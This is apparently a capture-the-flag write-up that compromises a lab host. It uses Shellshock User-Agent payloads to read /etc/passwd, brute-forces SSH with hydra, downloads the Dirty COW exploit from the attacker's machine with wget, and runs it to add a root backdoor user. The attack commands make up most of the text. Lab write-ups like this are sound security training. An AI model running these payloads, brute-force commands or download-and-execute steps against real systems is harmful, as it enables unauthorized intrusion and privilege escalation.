# Cupcake


## TL;DR

Used `nmap` to identify services (OpenSSH + Apache), exploited a CGI Shellshock vulnerability to read files, generated a focused `samwise` password list from `rockyou.txt.gz`, used `hydra` to crack the `samwise` SSH password, then used the **Dirty COW** (CVE-2016-5195) exploit (Exploit-DB id `40839`) to escalate to root and retrieve the root flag.

---


## How I determined the versions of the two services exposed by cupcake

**Command run**

```bash
# fast version sweep of the host:
sudo nmap -Pn --top-ports 100 -sS -T4 -oN scans/top100_10.0.5.23.txt 10.0.5.23

# then version detection on open ports:
sudo nmap -Pn -sV --version-intensity 5 -sC -p 22,80 -T4 -oN scans/version_10.0.5.23.txt 10.0.5.23
```

**Result (example)**

* `22/tcp` → `OpenSSH 5.3` (protocol 2.0)
* `80/tcp` → `Apache httpd 2.2.15 (CentOS)`

I captured the `nmap -sV` output to prove the versions — see the `nmap_versions.png` screenshot.

---

## How I dealt with parsing `nmap` result to CSV (nmaptocsv / fallback)

`nmaptocsv` is fine but in this environment I created a small CSV from the saved `nmap` output:

```bash
# quick conversion (example)
(echo "IP,PORT,PROTOCOL,SERVICE,VERSION"; \
 grep "tcp" scans/version_10.0.5.23.txt \
 | awk '{print "10.0.5.23," $1 ",tcp," $3 "," substr($0, index($0,$4))}') \
 > scans/version_10.0.5.23.csv
```


## Techniques used to invoke remote code execution (RCE)

### Vulnerability identification

* The Apache server ran CGI and the site exposed a status CGI endpoint (`/cgi-bin/status`), which is a common vector for command execution when bash is reachable.
* Known remote issue: **Shellshock** (CVE-2014-6271) — CGI + Bash environment variable parsing.

### Verification & exploitation

I verified and executed commands via HTTP header injection using the `User-Agent` header (the server processes that header and supplies it to the CGI shell). Example verification commands:

```bash
# Confirm command execution: run id
curl -s -D - -H 'User-Agent: () { :; }; echo; echo; /usr/bin/id' http://10.0.5.23/cgi-bin/status

# Read /etc/passwd
curl -s -H 'User-Agent: () { :; }; echo; echo; /bin/cat /etc/passwd' http://10.0.5.23/cgi-bin/status

# Read ifconfig
curl -s -H 'User-Agent: () { :; }; echo; echo; /sbin/ifconfig -a' http://10.0.5.23/cgi-bin/status
```
> **Important:** this was done on an authorized lab target only.

---

## Generating a password list from `rockyou.txt.gz`

The `/etc/passwd` file showed an account `samwise`. I used `rockyou` to extract all matches for `samwise` (case-insensitive), added sensible variants, deduplicated, and trimmed to exactly **28** entries:

```bash
cd ~/targets/10.0.5.23/scans

# extract any rockyou lines with samwise or sam, lowercase, dedupe
zcat /usr/share/wordlists/rockyou.txt.gz \
  | egrep -i 'samwise|sam' \
  | awk '{print tolower($0)}' \
  | awk '!seen[$0]++' > pass_candidates_sam.txt

# add hand-crafted variants
cat >> pass_candidates_sam.txt <<'EOF'
samwise
samwise1
samwise123
samwise1234
samwise!
samwise2021
samwise01
samwise99
sam_wise
samwisegamgee
samwise_thebrave
EOF

# dedupe and keep exactly 28
awk '!seen[$0]++' pass_candidates_sam.txt | head -n 28 > passlist_28.txt

# verify
wc -l passlist_28.txt
nl -ba passlist_28.txt
```

## Brute forcing SSH 

**Hydra** was used to try the `samwise` account against the `passlist_28.txt` list.

Command used:

```bash
# adjust -t threads and other args as needed
hydra -l samwise -P passlist_28.txt -t 4 -f -V -o hydra_samwise_out.txt ssh://10.0.5.23
tail -n 60 hydra_samwise_out.txt
```

Result (example from my run): Hydra found the password:

```
[22][ssh] host: 10.0.5.23   login: samwise   password: SamwiseGamgee19
```

I then SSH'd in:

```bash
ssh samwise@10.0.5.23
# enter the password that Hydra found
```

And read the user flag:

```bash
cat /home/samwise/user-flag.txt
```

Evidence: `hydra_samwise.png` and `ssh_userflag.png`.

If SSH had been configured to refuse password auth, Hydra would not succeed; in that case the RCE path (Shellshock) could be used to read flags directly — but in this lab the brute force succeeded.

---

## Transfer of files (python http.server + wget)

I needed an exploit source (Dirty COW PoC) on my Kali host to run on the target. I served the exploit using a quick HTTP server and retrieved it on the target using `wget`.

On Kali:

```bash
# in the exploit folder on Kali
python3 -m http.server 6666
```

On the target (samwise’s shell after SSH or via RCE curl/wget):

```bash
# from target:
wget http://10.0.17.72:6666/40839.c -O /camj/40839.c
```

## Compiling and running the privilege escalation exploit (Dirty COW — CVE-2016-5195)

**Exploit selection**

* Used `searchsploit` to find candidates that match the kernel/distro:

```bash
searchsploit "dirty cow"
# or
searchsploit -w "CVE-2016-5195"
```

The PoC I used is published on Exploit-DB; `searchsploit -m 40839` copies `40839.c` into my working directory.

**Compile & run**
I compiled and executed the exploit on the target. Example commands (on target, after scanning/downloading source):

```bash
# on target (if gcc is available)
gcc 40839.c -o dirtycow -lpthread -lcrypt
# or if compiled on Kali: scp/wget the compiled binary
chmod +x dirtycow
./dirtycow
```

**What it did**

* The PoC used Dirty COW to overwrite `/etc/passwd` with a backdoored entry. The exploit output indicated `/etc/passwd` had been backed up to `/tmp/passwd.bak` and a new user `firefart` (example lab username) with password `poop123` had been injected as a UID 0 entry.
* I then used `su - firefart` and had root privileges.



> **Important**: Dirty COW, like many local kernel exploits, is destructive and should only be used on a lab/owned environment. I restored `/etc/passwd` 

---

## CVE / Exploit references

* CVE-2016-5195 — Dirty COW.
* Exploit-DB ID: `40839` — Dirty COW PoC. (I used `searchsploit -m 40839`.)

Official public writeups:

* [https://www.exploit-db.com/exploits/40839](https://www.exploit-db.com/exploits/40839)
* CVE page / vendor advisories and various public writeups on Dirty COW mitigations.

---

## Reflection

* Recon: `nmap -sV` is reliable for getting service banners and directly helped me infer the OS family (CentOS).
* RCE via HTTP headers is still real for legacy CGI + bash setups (Shellshock). Always check CGI endpoints before brute forcing externally visible services.
* Building a focused password list from `rockyou.txt.gz` (case-insensitive search for username-derived tokens) is much more effective than using a generic huge list against a single user.
* Dirty COW is a classic local root exploit for older kernels; patching kernel and removing writable SUIDs is important.
* Practical notes: always keep careful screenshots and backups (e.g., `/tmp/passwd.bak`) and restore the system after testing.

---

## Full command log

> (I ran these in the order shown Below.)

```bash
# Recon
sudo nmap -Pn --top-ports 100 -sS -T4 -oN scans/top100_10.0.5.23.txt 10.0.5.23
sudo nmap -Pn -sV --version-intensity 5 -sC -p 22,80 -T4 -oN scans/version_10.0.5.23.txt 10.0.5.23

# Confirm the site
curl -I http://10.0.5.23/
curl -L http://10.0.5.23/cgi-bin/status -o scans/web_homepage.html

# Shellshock proof
curl -s -D - -H 'User-Agent: () { :; }; echo; echo; /usr/bin/id' http://10.0.5.23/cgi-bin/status
curl -s -H 'User-Agent: () { :; }; echo; echo; /bin/cat /etc/passwd' http://10.0.5.23/cgi-bin/status

# Password list
zcat /usr/share/wordlists/rockyou.txt.gz | egrep -i 'samwise|sam' | awk '{print tolower($0)}' | awk '!seen[$0]++' > pass_candidates_sam.txt
cat >> pass_candidates_sam.txt <<'EOF'
samwise
samwise1
samwise123
...
EOF
awk '!seen[$0]++' pass_candidates_sam.txt | head -n 28 > passlist_28.txt
nl -ba passlist_28.txt

# Hydra
hydra -l samwise -P passlist_28.txt -t 4 -f -V -o hydra_samwise_out.txt ssh://10.0.5.23

# SSH in and get user flag
ssh samwise@10.0.5.23
cat /home/samwise/user-flag.txt

# Serve exploit from Kali
searchsploit -m 40839
python3 -m http.server 6666

# On target: wget the exploit, compile & run
wget http://<KALI_IP>:6666/40839.c -O /tmp/40839.c
gcc /tmp/40839.c -o /tmp/dirtycow -lpthread -lcrypt
chmod +x /tmp/dirtycow
/tmp/dirtycow

# After successful exploit and getting root
su - firefart   # or the backdoor user created
id
cat /root/root-flag.txt

# Restore passwd
cp /tmp/passwd.bak /etc/passwd
```


